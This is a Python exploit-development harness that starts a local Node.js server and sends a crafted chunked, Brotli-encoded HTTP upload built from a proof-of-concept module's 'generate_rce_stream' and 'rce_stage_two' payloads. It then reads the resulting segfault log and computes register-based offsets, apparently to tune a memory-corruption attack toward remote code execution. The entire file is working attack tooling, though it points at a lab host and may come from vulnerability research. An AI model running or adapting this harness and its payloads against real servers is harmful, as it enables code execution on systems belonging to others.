import subprocess, time, socket, os, re, sys, sys as _s
sys.path.insert(0, os.path.dirname(__file__))
import poc
NODE=sys.argv[1]
N=int(sys.argv[2]) if len(sys.argv)>2 else 6
UV=sys.argv[3] if len(sys.argv)>3 else 'default'
LOG='/tmp/segv_ci.log'
prefix=bytes((i*7+3)&0xff for i in range(1024))
first=poc.generate_rce_stream(prefix,0xffffff)+b'\x00'*3
second=poc.rce_stage_two(0x7fffffff,256)
def chunk(d): return f"{len(d):x}\r\n".encode()+d+b"\r\n"
headers=b"POST /upload HTTP/1.1\r\nHost: lab\r\nContent-Type: application/json\r\nContent-Encoding: br\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n"
server=os.environ.get('SERVER_JS') or os.path.join(os.path.dirname(__file__),'server.js')
def one():
    if os.path.exists(LOG): os.unlink(LOG)
    env=os.environ.copy(); env['SEGV_LOG']=LOG
    if UV!='default': env['UV_THREADPOOL_SIZE']=UV
    p=subprocess.Popen([NODE,server],stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL,env=env)
    ok=False
    for _ in range(100):
        try:
            s=socket.create_connection(('127.0.0.1',3000),timeout=0.5); s.close(); ok=True; break
        except OSError: time.sleep(0.05)
    if not ok: p.kill(); return 'NOUP'
    s=socket.create_connection(('127.0.0.1',3000),timeout=5); s.settimeout(5)
    s.sendall(headers+chunk(first)); time.sleep(0.5)
    try: s.sendall(chunk(second)+b"0\r\n\r\n")
    except OSError: pass
    try:
        while s.recv(4096): pass
    except Exception: pass
    s.close()
    try: p.wait(timeout=3)
    except Exception: p.kill()
    txt=''
    for _ in range(40):
        if os.path.exists(LOG):
            txt=open(LOG).read()
            if 'rip=' in txt: break
        time.sleep(0.05)
    return txt.strip()
for i in range(N):
    line=one()
    m=re.search(r'rbp=([0-9a-f]+).*ring=([0-9a-f]+)',line)
    if m:
        rbp=int(m.group(1),16); ring=int(m.group(2),16); T=rbp+8
        delta=(T-ring)&0xffffffff; P=(delta+0x2800)&0xffffffff; src=(P-0x2800-0xbfe1)&0x3ff
        print(f"RESULT {i} rbp={rbp:#x} ring={ring:#x} delta={delta:#x} P={P:#x} src={src:#x}",flush=True)
    else:
        print('RESULT',i,line,flush=True)
